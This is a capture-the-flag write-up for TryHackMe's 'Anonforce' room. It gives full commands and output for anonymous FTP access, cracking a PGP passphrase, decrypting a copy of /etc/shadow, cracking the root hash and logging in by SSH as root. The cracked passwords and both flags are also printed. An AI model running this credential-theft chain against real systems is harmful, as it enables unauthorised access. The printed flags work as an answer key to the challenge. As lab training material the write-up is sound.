# Anonforce — TryHackMe Writeup

**Challenge:** Anonforce  
**Category:** Linux  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/bsidesgtanonforce](https://tryhackme.com/room/bsidesgtanonforce)  
**Target OS:** Linux (Ubuntu 16.04)  
**Solver:** zham

**Flags:**
- User Flag: `606083fd33beb1284fc51f411a706af8`
- Root Flag: `f706456440c7af4187810c31c6cebdce`

---

## Description

"boot2root machine for FIT and bsides guatemala CTF"

A Linux boot2root machine where anonymous FTP exposes the entire filesystem. The path to root involves downloading a PGP-encrypted backup, cracking the passphrase, decrypting a shadow file, cracking the root password hash, and SSHing in as root.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `ftp`, `gpg2john`, `john`, `gpg`, `ssh`

---

## Step 1: Connect to TryHackMe VPN

```bash
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

Wait until you see:
```
Initialization Sequence Completed
```

Keep this terminal open. Open a new terminal for the next steps.

---

## Step 2: Scan the Target (Nmap)

```bash
nmap -sV -sC 10.49.180.220
```

**Result:**
```
21/tcp open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
```

**What we found:**
- Port 21 — FTP with **anonymous login enabled**, and the entire filesystem is exposed
- Port 22 — SSH for final root access
- A suspicious folder `notread` is visible and writeable

---

## Step 3: FTP Anonymous Login — Get user.txt

```bash
ftp 10.49.180.220
```

```
Name: anonymous
Password: (press Enter — leave blank)
```

Once logged in, navigate to the user's home directory and download the flag:

```
ftp> cd home/melodias
ftp> get user.txt
```

Back in your local terminal:

```bash
cat user.txt
```

**Result:**
```
606083fd33beb1284fc51f411a706af8
```

✅ **FLAG 1 (User Flag): `606083fd33beb1284fc51f411a706af8`**

---

## Step 4: Download PGP Files from /notread

Still in the FTP session, navigate to the hidden directory:

```
ftp> cd /notread
ftp> get backup.pgp
ftp> get private.asc
ftp> bye
```

---

## Step 5: Crack the PGP Key Passphrase

Convert the PGP private key to a format John the Ripper can crack:

```bash
gpg2john private.asc > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Result:**
```
xbox360          (anonforce)
1g 0:00:00:00 DONE
```

✅ **PGP Passphrase: `xbox360`**

---

## Step 6: Decrypt the Backup

Import the private key and decrypt the backup:

```bash
gpg --import private.asc
# Enter passphrase: xbox360

gpg --decrypt backup.pgp
```

**Result (truncated):**
```
root:$6$07nYFaYf$F4VMaegmz7dKjsTukBLh6cP01iMmL7CiQDt1ycIm6a.bsOIBp0DwXVb9XI2EtULXJzBtaMZMNd2tV4uob5RVM0:18120:0:99999:7:::
...
melodias:$1$xDhc6S6G$IQHUW5ZtMkBQ5pUMjEQtL1:18120:0:99999:7:::
```

The backup is the `/etc/shadow` file — containing password hashes for all users including **root**.

---

## Step 7: Crack Root's Password Hash

Save the root hash and crack it:

```bash
echo 'root:$6$07nYFaYf$F4VMaegmz7dKjsTukBLh6cP01iMmL7CiQDt1ycIm6a.bsOIBp0DwXVb9XI2EtULXJzBtaMZMNd2tV4uob5RVM0:18120:0:99999:7:::' > roothash.txt

john roothash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Result:**
```
hikari           (root)
1g 0:00:00:05 DONE
```

✅ **Root Password: `hikari`**

---

## Step 8: SSH as Root — Get root.txt

```bash
ssh root@10.49.180.220
# Password: hikari

cat /root/root.txt
```

**Result:**
```
f706456440c7af4187810c31c6cebdce
```

✅ **FLAG 2 (Root Flag): `f706456440c7af4187810c31c6cebdce`**

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| User Flag | `/home/melodias/user.txt` via FTP | `606083fd33beb1284fc51f411a706af8` |
| Root Flag | `/root/root.txt` via SSH as root | `f706456440c7af4187810c31c6cebdce` |

---

## Attack Chain Summary

```
Nmap scan → FTP anonymous login + SSH
   ↓
FTP login (anonymous) → full filesystem exposed
   ↓
/home/melodias/user.txt → User Flag
   ↓
/notread/backup.pgp + private.asc → PGP encrypted backup
   ↓
gpg2john + john → PGP passphrase: xbox360
   ↓
gpg --decrypt → /etc/shadow contents (root hash)
   ↓
john + rockyou.txt → root password: hikari
   ↓
ssh root@target → cat /root/root.txt → Root Flag
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service detection |
| `ftp` | Anonymous login and file download |
| `gpg2john` | Convert PGP private key to crackable hash |
| `john` | Crack PGP passphrase and root password hash |
| `gpg` | Import key and decrypt the backup |
| `ssh` | Login as root for final flag |

---

## Key Takeaways

1. **Anonymous FTP is dangerous** — exposing the root filesystem via FTP is a critical misconfiguration
2. **Hidden directories still get scanned** — nmap's `ftp-anon` script reveals all directory listings including `notread`
3. **PGP passphrases can be cracked** — short or common passphrases in rockyou.txt fall quickly with `gpg2john` + `john`
4. **`/etc/shadow` is game over** — if an attacker gets the shadow file, offline cracking of weak passwords is trivial
5. **Short passwords crack fast** — `hikari` and `xbox360` were both cracked in under 10 seconds
6. **Always check for writeable FTP directories** — the `notread` folder was world-writeable, which could also allow uploading malicious files
